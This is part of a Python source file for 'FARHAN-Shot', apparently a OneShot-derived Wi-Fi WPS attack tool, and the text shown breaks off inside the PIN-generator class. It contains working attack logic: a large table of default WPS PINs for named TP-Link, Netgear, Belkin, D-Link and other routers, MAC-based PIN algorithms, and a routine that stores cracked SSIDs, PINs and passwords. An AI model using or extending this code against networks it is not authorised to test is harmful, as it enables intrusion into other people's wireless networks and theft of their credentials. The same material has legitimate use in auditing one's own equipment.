#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys
import subprocess
import os
import tempfile
import shutil
import atexit
import re
import codecs
import socket
import pathlib
import time
import logging
import traceback
from datetime import datetime
import collections
import statistics
import csv
import hashlib
import base64
from pathlib import Path
from typing import Dict

# ── FARHAN-Shot diagnostic logger ─────────────────────────────────────────────
_LOG_FILE = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'farhan_shot.log')

def _setup_logger():
    """Configure file + console logging for the session."""
    logger = logging.getLogger('farhan_shot')
    logger.setLevel(logging.DEBUG)
    if logger.handlers:          # already configured — don't add duplicate handlers
        return logger
    fmt = logging.Formatter('[%(asctime)s] %(levelname)-7s %(message)s', '%H:%M:%S')
    # File handler — always DEBUG level, keeps full trace
    try:
        fh = logging.FileHandler(_LOG_FILE, encoding='utf-8')
        fh.setLevel(logging.DEBUG)
        fh.setFormatter(fmt)
        logger.addHandler(fh)
    except OSError:
        pass   # read-only filesystem — degrade gracefully
    return logger

log = _setup_logger()
# ── End logger setup ───────────────────────────────────────────────────────────
# --- Inbuilt color definitions (from colors.py) ---
red = "\033[1;31m"
green = "\033[1;32m"
yellow = "\033[1;33m"
blue = "\033[1;34m"
magenta = "\033[1;35m"
cyan = "\033[1;36m"
light_gray = "\033[1;37m"
dark_gray = "\033[1;90m"
light_red = "\033[1;91m"
light_green = "\033[1;92m"
light_yellow = "\033[1;93m"
light_blue = "\033[1;94m"
light_magenta = "\033[1;95m"
light_cyan = "\033[1;96m"
white = "\033[1;97m"
reset = "\033[0m"
bg_black = "\033[1;40m"
bg_red = "\033[1;41m"
bg_green = "\033[1;42m"
bg_yellow = "\033[1;43m"
bg_blue = "\033[1;44m"
bg_magenta = "\033[1;45m"
bg_cyan = "\033[1;46m"
bg_light_gray = "\033[1;47m"
RED = red
GREEN = green
YELLOW = yellow
BLUE = blue
MAGENTA = magenta
CYAN = cyan
LIGHT_GRAY = light_gray
DARK_GRAY = dark_gray
LIGHT_RED = light_red
LIGHT_GREEN = light_green
LIGHT_YELLOW = light_yellow
LIGHT_BLUE = light_blue
LIGHT_MAGENTA = light_magenta
LIGHT_CYAN = light_cyan
WHITE = white
RESET = reset
BG_BLACK = bg_black
BG_RED = bg_red
BG_GREEN = bg_green
BG_YELLOW = bg_yellow
BG_BLUE = bg_blue
BG_MAGENTA = bg_magenta
BG_CYAN = bg_cyan
BG_LIGHT_GRAY = bg_light_gray
bold = "\033[1m"
dim = "\033[2m"
underline = "\033[4m"
blink = "\033[5m"
reverse = "\033[7m"
hidden = "\033[8m"
# --- End of inbuilt color definitions ---

# ── Banner integrity protection ────────────────────────────────────────────────
# Banner data is base64-encoded.  The SHA-256 of the decoded bytes is stored in
# _BANNER_SIG.  Any modification to developer information will break the check
# and cause the script to refuse to run.
_BANNER_DATA = (
    b'CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtSfQp7WX0gWypd'
    b'e1J9IHtDfVRvb2wgICAgIDp7Un0ge0d9RkFSSEFOLVNob3R7Un0Ke1l9IFsqXXtSfSB7Q31WZXJz'
    b'aW9uICA6e1J9IHtHfTIuMC4xe1J9CntZfSBbKl17Un0ge0N9QXV0aG9yICAgOntSfSB7R31GQVJI'
    b'QU57Un0Ke1l9IFsqXXtSfSB7Q31HaXRodWIgICA6e1J9IHtHfWdpdGh1Yi5jb20vR3RhamlzYW57'
    b'Un0Ke1l9IFsqXXtSfSB7Q31CYXNlZCBvbiA6e1J9IHtHfU9uZVNob3QgMC4wLjIgKGMpIDIwMTcg'
    b'cm9mbDBye1J9CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtS'
    b'fQo='
)
_BANNER_SIG = 'a4e47ecde650ebd312b390778f78fc2dd81666ec71a85508e0ca6ff5c7cf6d35'


def _verify_banner_integrity():
    """Verify that the banner developer info has not been tampered with."""
    raw = base64.b64decode(_BANNER_DATA)
    if hashlib.sha256(raw).hexdigest() != _BANNER_SIG:
        print("\033[1;31m[!] Integrity check failed: developer information has been tampered with.\033[0m")
        sys.exit(1)


def _load_banner():
    """Decode, verify, and return the coloured banner string."""
    _verify_banner_integrity()
    raw = base64.b64decode(_BANNER_DATA)
    return raw.decode().format(Y=yellow, G=green, C=cyan, R=reset)
# ── End banner protection ──────────────────────────────────────────────────────

ok = f'{green}[{white}+{green}]{reset}'
err = f'{red}[{white}-{red}]{reset}'
ask = f'{cyan}[{white}?{cyan}]{reset}'
info = f'{blue}[{white}i{blue}]{reset}'
warn = f'{yellow}[{white}!{yellow}]{reset}'
p_status = f'{green}[{white}P{green}]{reset}'

# Config loading removed for security - config.txt was empty


def save_entry(ssid, pin, psk, file_path="store/FARHAN-Shot_crack_data.txt"):
    """
    Saves the provided username, pin, password, and timestamp to the specified file.
    :param username: The username to save.
    :param pin: The pin to save.
    :param password: The password to save.
    :param file_path: Path to the file where the data will be saved.
    """
    try:
        if not os.path.exists(file_path):
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
            open(file_path, 'w').close()

        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d %I:%M:%S %p")

        entry = (
            f"➠ TOOL: FARHAN-Shot by @Gtajisan \n"
            f"➠ SSID: {ssid}\n"
            f"➠ PIN: {pin}\n"
            f"➠ Pass: {psk}\n"
            f"➠ TIME: {timestamp}\n"
            "----------------------------------------\n"
        )

        with open(file_path, "a") as file:
            file.write(entry)

        print(f"Data saved successfully at: {file_path}")
    except Exception as e:
        print(f"Error saving data: {e}")


def isAndroid():
    return bool(hasattr(sys, 'getandroidapilevel'))

class AndroidNetwork:
    def __init__(self):
        self.ENABLED_SCANNING = 0

    def storeAlwaysScanState(self):
        settings_cmd = ['settings', 'get', 'global', 'wifi_scan_always_enabled']

        try:
            is_scanning_on = subprocess.run(settings_cmd,
                encoding='utf-8', stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True
            )
            is_scanning_on = is_scanning_on.stdout.strip()

            if is_scanning_on == '1':
                self.ENABLED_SCANNING = 1
        except subprocess.CalledProcessError as e:
            print(f"{err} Error while retrieving scan state: {e}")

    def disableWifi(self, force_disable: bool = False, whisper: bool = False):
        if not whisper:
            print(f'{info} Android: disabling Wi-Fi')

        wifi_disable_scanner_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'disabled']
        wifi_disable_always_scanning_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'disabled']

        # Improved Android support: non-fatal errors — skip instead of crashing
        # Ref: https://github.com/chickendrop89/OneShot-Extended (android.py)
        try:
            subprocess.run(wifi_disable_scanner_cmd)
        except subprocess.CalledProcessError:
            print(f'{warn} Android: failed to disable Wi-Fi scanner, skipping')

        if self.ENABLED_SCANNING == 1 or force_disable:
            try:
                subprocess.run(wifi_disable_always_scanning_cmd)
            except subprocess.CalledProcessError:
                print(f'{warn} Android: failed to disable always-on scanning, skipping')

        time.sleep(3)

    def enableWifi(self, force_enable: bool = False, whisper: bool = False):
        if not whisper:
            print(f'{info} Android: Enabling Wi-Fi')

        wifi_enable_scanner_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'enabled']
        wifi_enable_always_scanning_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'enabled']

        # Improved Android support: non-fatal errors — skip instead of crashing
        # Ref: https://github.com/chickendrop89/OneShot-Extended (android.py)
        try:
            subprocess.run(wifi_enable_scanner_cmd)
        except subprocess.CalledProcessError:
            print(f'{warn} Android: failed to enable Wi-Fi scanner, skipping')

        if self.ENABLED_SCANNING == 1 or force_enable:
            try:
                subprocess.run(wifi_enable_always_scanning_cmd)
            except subprocess.CalledProcessError:
                print(f'{warn} Android: failed to enable always-on scanning, skipping')

            
class NetworkAddress:
    def __init__(self, mac):
        if isinstance(mac, int):
            self._int_repr = mac
            self._str_repr = self._int2mac(mac)
        elif isinstance(mac, str):
            self._str_repr = mac.replace('-', ':').replace('.', ':').upper()
            self._int_repr = self._mac2int(mac)
        else:
            raise ValueError(f'{info} MAC address must be string or integer')

    @property
    def string(self):
        return self._str_repr

    @string.setter
    def string(self, value):
        self._str_repr = value
        self._int_repr = self._mac2int(value)

    @property
    def integer(self):
        return self._int_repr

    @integer.setter
    def integer(self, value):
        self._int_repr = value
        self._str_repr = self._int2mac(value)

    def __int__(self):
        return self.integer

    def __str__(self):
        return self.string

    def __iadd__(self, other):
        self.integer += other

    def __isub__(self, other):
        self.integer -= other

    def __eq__(self, other):
        return self.integer == other.integer

    def __ne__(self, other):
        return self.integer != other.integer

    def __lt__(self, other):
        return self.integer < other.integer

    def __gt__(self, other):
        return self.integer > other.integer

    @staticmethod
    def _mac2int(mac):
        return int(mac.replace(':', ''), 16)

    @staticmethod
    def _int2mac(mac):
        mac = hex(mac).split('x')[-1].upper()
        mac = mac.zfill(12)
        mac = ':'.join(mac[i:i+2] for i in range(0, 12, 2))
        return mac

    def __repr__(self):
        return 'NetworkAddress(string={}, integer={})'.format(
            self._str_repr, self._int_repr)


class WPSpin:
    """WPS pin generator"""
    def __init__(self):
        self.ALGO_MAC = 0       # PIN computed purely from MAC address
        self.ALGO_EMPTY = 1     # Empty / blank PIN
        self.ALGO_STATIC = 2    # Hardcoded static PIN value
        self.ALGO_STATIC_DB = 3 # Static PIN(s) loaded from pins.csv at runtime
        self.ALGO_MACSN = 4     # PIN computed from MAC + serial number (SN='' fallback)

        self.algos = {
            'pin24': {'name': '24-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin24},
            'pin28': {'name': '28-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin28},
            'pin32': {'name': '32-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin32},
            'pinDLink': {'name': 'D-Link PIN', 'mode': self.ALGO_MAC, 'gen': self.pinDLink},
            'pinDLink1': {'name': 'D-Link PIN +1', 'mode': self.ALGO_MAC, 'gen': self.pinDLink1},
            'pinASUS': {'name': 'ASUS PIN', 'mode': self.ALGO_MAC, 'gen': self.pinASUS},
            'pinAirocon': {'name': 'Airocon Realtek', 'mode': self.ALGO_MAC, 'gen': self.pinAirocon},
            'pinEmpty': {'name': 'Empty PIN', 'mode': self.ALGO_EMPTY, 'gen': lambda mac: ''},
            'pinCisco': {'name': 'Cisco', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1234567},
            'pinBrcm1': {'name': 'Broadcom 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 2017252},
            'pinBrcm2': {'name': 'Broadcom 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4626484},
            'pinBrcm3': {'name': 'Broadcom 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 7622990},
            'pinBrcm4': {'name': 'Broadcom 4', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6232714},
            'pinBrcm5': {'name': 'Broadcom 5', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1086411},
            'pinBrcm6': {'name': 'Broadcom 6', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3195719},
            'pinAirc1': {'name': 'Airocon 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3043203},
            'pinAirc2': {'name': 'Airocon 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 7141225},
            'pinDSL2740R': {'name': 'DSL-2740R', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6817554},
            'pinRealtek1': {'name': 'Realtek 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9566146},
            'pinRealtek2': {'name': 'Realtek 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9571911},
            'pinRealtek3': {'name': 'Realtek 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4856371},
            'pinUpvel': {'name': 'Upvel', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 2085483},
            'pinUR814AC': {'name': 'UR-814AC', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4397768},
            'pinUR825AC': {'name': 'UR-825AC', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 529417},
            'pinOnlime': {'name': 'Onlime', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9995604},
            'pinEdimax': {'name': 'Edimax', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3561153},
            'pinThomson': {'name': 'Thomson', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6795814},
            'pinHG532x': {'name': 'HG532x', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3425928},
            'pinH108L': {'name': 'H108L', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9422988},
            'pinONO': {'name': 'CBN ONO', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9575521},
            # TP-Link routers (static PIN generation)
            'pinTLWR741N': {'name': 'TP-Link WR741N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 66870913},
            'pinTLWR841N': {'name': 'TP-Link WR841N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 85075542},
            'pinTLWR842ND': {'name': 'TP-Link WR842ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 55117319},
            'pinTDW8960N': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37211202},
            'pinTDW8960N_90F652DE231B': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 95817149},
            'pinTDW8960N_F8D1117DCC54': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 41441282},
            'pinTDW8960N_90F65248E173': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 20917784},
            'pinTDW8960N_90F65256': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 56738209},
            'pinTDW8961ND_90F65256935C': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 56738209},
            'pinTDW8961ND_B0487AD5E46D': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40176451},
            'pinTDW8961ND_B0487AD1CC79': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37493691},
            'pinTDW8961ND_B0487AF0B108': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 57739601},
            'pinTDW8961ND_B0487AD5E7A6': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40184708},
            'pinTDW8961ND_B0487AD5E066': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40166148},
            'pinTDW8961ND_F8D118F2DFA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 93834186},
            'pinTDW8961ND_F8D118F21A3': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 93802598},
            'pinTDW8961ND_B0487AD1D0EB': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37505073},
            'pinTDW8961ND_B0487AF5D82B': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 61116597},
            'pinTDW8961ND_B0487AD1CCCA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494506},
            'pinTDW8961ND_B0487AD1CC9E': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494063},
            'pinTDW8961ND_B0487AD1CAA5': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37489014},
            'pinTDW8961ND_B0487AD1CD68': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37496081},
            'pinTDW8961ND_B0487AD1CCDC9': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494650},
            # Netgear devices
            'pinNetgearDGN1000': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19004938},
            'pinNetgearDGN1000_2': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 82234577},
            'pinNetgearDGN1000_3': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 30022645},
            'pinNetgearDGN1000_4': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 32312966},
            'pinNetgearDGN1000_5': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 27334959},
            'pinNetgearWNR2000': {'name': 'Netgear WNR2000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 50292127},
            'pinNetgearDGN2000': {'name': 'Netgear DGN2000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38686191},
            'pinNetgearDG834GU': {'name': 'Netgear DG834GU', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 64426679},
            # Belkin devices
            'pinBelkinF9J1102': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19366838},
            'pinBelkinF9J1102_2': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 87279320},
            'pinBelkinF9J1102_3': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 83469909},
            'pinBelkinF7D4401': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 15310828},
            'pinBelkinF7D4401_2': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 36323364},
            'pinBelkinF7D4401_3': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 17579957},
            'pinBelkinF5D8635': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 12885381},
            'pinBelkinF5D8635_2': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 29874590},
            # Netcomm devices
            'pinNetcommNB6Plus4W': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 13948696},
            'pinNetcommNB6Plus4W_2': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 17002318},
            'pinNetcommNB304N': {'name': 'Netcomm NB304N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 71876160},

            # D-Link devices
            'pinDLinkDIR655': {'name': 'D-Link DIR-655', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 95061771},
            'pinDLinkDSL2740B_F1': {'name': 'D-Link DSL-2740B-F1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 44686871},
            'pinDLinkDSL2740B': {'name': 'D-Link DSL-2740B', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 59185239},

            # Talk Talk Devices
            'pinTalkTalk4E26D4': {'name': 'TalkTalk', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 51217563},

            # Billion devices
            'pinBillion7800NL': {'name': 'Billion BiPac 7800NL', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19951683},

            # MediaPack devices
            'pinMediaPack252MP252BW': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38384127},
            'pinMediaPack252MP252BW2': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38322921},
            'pinMediaPack252MP252BW3': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 42390480},

            # Asus devices
            'pinAsusDSLN10': {'name': 'ASUS DSL-N10', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 77898951},

            # Edimax devices
            'pinEdimax': {'name': 'Edimax', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 26713366},

            # Sapido devices
            'pinSapidoRB1602': {'name': 'Sapido RB-1602', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 79679190},
            # New MAC-based algorithms
            'pinEasybox': {'name': 'EasyBox', 'mode': self.ALGO_MAC, 'gen': self.pinEasybox},
            'pinArris': {'name': 'Arris', 'mode': self.ALGO_MAC, 'gen': self.pinArris},
            'pinTrendNet': {'name': 'TrendNet', 'mode': self.ALGO_MAC, 'gen': self.pinTrendNet},
            # CSV database-backed static PINs (loaded per-MAC at runtime)
            'pinGeneric': {'name': 'Static (DB)', 'mode': self.ALGO_STATIC_DB, 'gen': lambda mac: '', 'static': []},

            # ── 3WiFi extended algorithms (ported from 3wifi-wpspin) ─────────────

            # Extended bit-range variants (whole MAC integer truncated)
            'pin36':  {'name': '36-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin36},
            'pin40':  {'name': '40-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin40},
            'pin44':  {'name': '44-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin44},
            'pin48':  {'name': '48-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin48},

            # Byte-reversal variants
            'pin24rh': {'name': 'Reverse-byte 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rh},
            'pin32rh': {'name': 'Reverse-byte 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rh},
            'pin48rh': {'name': 'Reverse-byte 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rh},

            # Nibble-reversal variants
            'pin24rn': {'name': 'Reverse-nibble 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rn},
            'pin32rn': {'name': 'Reverse-nibble 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rn},
            'pin48rn': {'name': 'Reverse-nibble 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rn},

            # Bit-reversal variants
            'pin24rb': {'name': 'Reverse-bits 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rb},
            'pin32rb': {'name': 'Reverse-bits 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rb},
            'pin48rb': {'name': 'Reverse-bits 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rb},

            # NIC arithmetic
            'pinInvNIC':    {'name': 'Inv NIC to PIN', 'mode': self.ALGO_MAC, 'gen': self.pinInvNIC},
            'pinNIC2':      {'name': 'NIC * 2',        'mode': self.ALGO_MAC, 'gen': self.pinNIC2},
            'pinNIC3':      {'name': 'NIC * 3',        'mode': self.ALGO_MAC, 'gen': self.pinNIC3},

            # OUI ↔ NIC arithmetic
            'pinOUIaddNIC': {'name': 'OUI + NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIaddNIC},
            'pinOUIsubNIC': {'name': 'OUI - NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIsubNIC},
            'pinOUIxorNIC': {'name': 'OUI ^ NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIxorNIC},

            # MAC+SN algorithms (Arcadyan/Vodafone DSL engine — SN='' uses MAC-derived fallback)
            'pinBelkin':     {'name': 'Belkin',            'mode': self.ALGO_MACSN, 'gen': self.pinBelkin},
            'pinEasyBoxDSL': {'name': 'EasyBox DSL',       'mode': self.ALGO_MACSN, 'gen': self.pinEasyBoxDSL},
            'pinLivebox':    {'name': 'Livebox Arcadyan',  'mode': self.ALGO_MACSN, 'gen': self.pinLivebox},

            # ── Additional vendor MAC-based algorithms ────────────────────────────
            # ZTE routers: XOR of last 4 MAC bytes with magic constant
            'pinZTE':        {'name': 'ZTE',               'mode': self.ALGO_MAC, 'gen': self.pinZTE},
            # Huawei HG-series: nibble-XOR accumulation across all 6 bytes
            'pinHuawei':     {'name': 'Huawei HG',         'mode': self.ALGO_MAC, 'gen': self.pinHuawei},
            # Sercomm (ISP-branded) boards: rotated NIC with prime multiplier
            'pinSercomm':    {'name': 'Sercomm',           'mode': self.ALGO_MAC, 'gen': self.pinSercomm},
            # Ralink / MediaTek chipset routers: byte-XOR between symmetric pairs
            'pinRalink':     {'name': 'Ralink / MediaTek', 'mode': self.ALGO_MAC, 'gen': self.pinRalink},
            # Newer TP-Link (non-static): weighted byte sum
            'pinTPLinkMac':  {'name': 'TP-Link (MAC)',     'mode': self.ALGO_MAC, 'gen': self.pinTPLinkMac},
        }


    @staticmethod
    def checksum(pin):
        """
        Standard WPS checksum algorithm.
        @pin — A 7 digit pin to calculate the checksum for.
        Returns the checksum value.
        """
        accum = 0
        while pin:
            accum += (3 * (pin % 10))
            pin = int(pin / 10)
            accum += (pin % 10)
            pin = int(pin / 10)
        return (10 - accum % 10) % 10

    def generate(self, algo, mac):
        """
        WPS pin generator
        @algo — the WPS pin algorithm ID
        Returns the WPS pin string value
        """
        mac = NetworkAddress(mac)
        if algo not in self.algos:
            log.error('generate: unknown algo %r', algo)
            raise ValueError(f'{err} Invalid WPS pin algorithm')
        algo_entry = self.algos[algo]
        try:
            # ALGO_MACSN: pass mac integer + empty serial number (no SN from WPS scan)
            if algo_entry['mode'] == self.ALGO_MACSN:
                pin = algo_entry['gen'](mac, '')
            else:
                pin = algo_entry['gen'](mac)
        except Exception as exc:
            log.error('generate: algo %r raised %s — %s', algo, type(exc).__name__, exc)
            log.debug(traceback.format_exc())
            return None
        # If the generator returned a string (pre-formatted with checksum, or an
        # empty placeholder for NULL PIN), return it directly — do NOT run the
        # integer checksum pipeline, which would raise TypeError.
        if isinstance(pin, str):
            log.debug('generate: algo=%-20s mac=%s pin=%r (string, returned as-is)',
                      algo, mac.string, pin)
            return pin
        # ── 8-digit integers already encode the checksum ──────────────────────
        # Static DB entries like pinTLWR741N return a complete 8-digit WPS PIN
        # (e.g. 66870913). Applying % 10000000 would corrupt it.  Detect by
        # value size: a raw 7-digit base never exceeds 9999999; anything ≥
        # 10000000 is already the full PIN.
        if pin >= 10000000:
            result = str(pin).zfill(8)
            log.debug('generate: algo=%-20s mac=%s pin=%s (8-digit, returned as-is)',
                      algo, mac.string, result)
            return result
        # Standard pipeline: reduce to 7 digits then append WPS checksum digit
        pin7 = pin % 10000000
        result = str(pin7) + str(self.checksum(pin7))
        result = result.zfill(8)
        log.debug('generate: algo=%-20s mac=%s pin=%s', algo, mac.string, result)
        return result

    def getAll(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC
        """
        res = []
        for ID, algo in self.algos.items():
            if algo['mode'] == self.ALGO_STATIC_DB:
                continue
            if algo['mode'] == self.ALGO_STATIC and not get_static:
                continue
            item = {}
            item['id'] = ID
            if algo['mode'] == self.ALGO_STATIC:
                item['name'] = 'Static PIN — ' + algo['name']
            else:
                item['name'] = algo['name']
            item['pin'] = self.generate(ID, mac)
            res.append(item)
        return res

    def getList(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC as list.
        Skips any algo that returns None (generation error).
        Empty string '' (NULL PIN) is kept — it is a legitimate WPS PIN.
        """
        res = []
        for ID, algo in self.algos.items():
            if algo['mode'] == self.ALGO_STATIC_DB:
                continue
            if algo['mode'] == self.ALGO_STATIC and not get_static:
                continue
            pin = self.generate(ID, mac)
            if pin is None:
                log.warning('getList: algo %s returned None for %s — skipping', ID, mac)
                continue
            res.append(pin)
        return res

    def getSuggested(self, mac):
        """
        Get all suggested WPS pin's for single MAC.
        Returns a list of dicts: {id, name, pin}.
        NULL PIN (empty string '') is included and labelled clearly.
        """
        algos = self._suggest(mac)
        log.debug('getSuggested: MAC=%s, algos=%s', mac, algos)
        res = []
        for ID in algos:
            algo = self.algos[ID]
            item = {'id': ID}
            if algo['mode'] == self.ALGO_STATIC_DB:
                # Expand CSV-backed static PINs into individual entries
                for static_pin in self.algos['pinGeneric']['static']:
                    if static_pin:
                        res.append({'id': 'pinGeneric', 'name': 'Static PIN (DB)', 'pin': static_pin})
            elif algo['mode'] == self.ALGO_STATIC:
                pin = self.generate(ID, mac)
                if pin is None:
                    log.warning('getSuggested: algo %s returned None for %s', ID, mac)
                    continue
                item['name'] = 'Static PIN — ' + algo['name']
                item['pin'] = pin
                res.append(item)
            else:
                pin = self.generate(ID, mac)
                if pin is None:
                    log.warning('getSuggested: algo %s returned None for %s', ID, mac)
                    continue
                item['name'] = algo['name']
                # Show NULL PIN label so the user can identify it in the menu
                item['pin'] = pin if pin != '' else ''
                if pin == '':
                    item['name'] = algo['name'] + '  [NULL / empty PIN]'
                res.append(item)
        # Clear CSV cache — _suggest() rebuilds it on next invocation
        self.algos['pinGeneric']['static'].clear()
        log.debug('getSuggested: result for %s = %d entries', mac, len(res))
        return res

    def getSuggestedList(self, mac):
        """
        Get all suggested WPS pin's for single MAC as list.
        CSV-backed (ALGO_STATIC_DB) entries are expanded directly;
        computed algos are generated normally.

        IMPORTANT: empty string '' is a valid NULL PIN — do NOT skip it.
        Only skip None (generation error) and non-string/non-empty garbage.
        """
        algos = self._suggest(mac)
        log.debug('getSuggestedList: MAC=%s, suggested algos=%s', mac, algos)
        res = []
        for algo_id in algos:
            algo = self.algos[algo_id]
            if algo['mode'] == self.ALGO_STATIC_DB:
                # Expand static CSV pins directly — do NOT call generate()
                for p in self.algos['pinGeneric']['static']:
                    if p:           # skip genuinely empty CSV rows
                        res.append(p)
                        log.debug('getSuggestedList: pinGeneric CSV pin=%s', p)
            else:
                pin = self.generate(algo_id, mac)
                # ── NULL PIN guard: empty string '' IS valid — only skip None ──
                if pin is None:
                    log.warning('getSuggestedList: algo %s returned None for %s', algo_id, mac)
                    continue
                res.append(pin)
                log.debug('getSuggestedList: algo=%-20s pin=%r', algo_id, pin)
        # Clear CSV cache — _suggest() will rebuild it on next call
        self.algos['pinGeneric']['static'].clear()
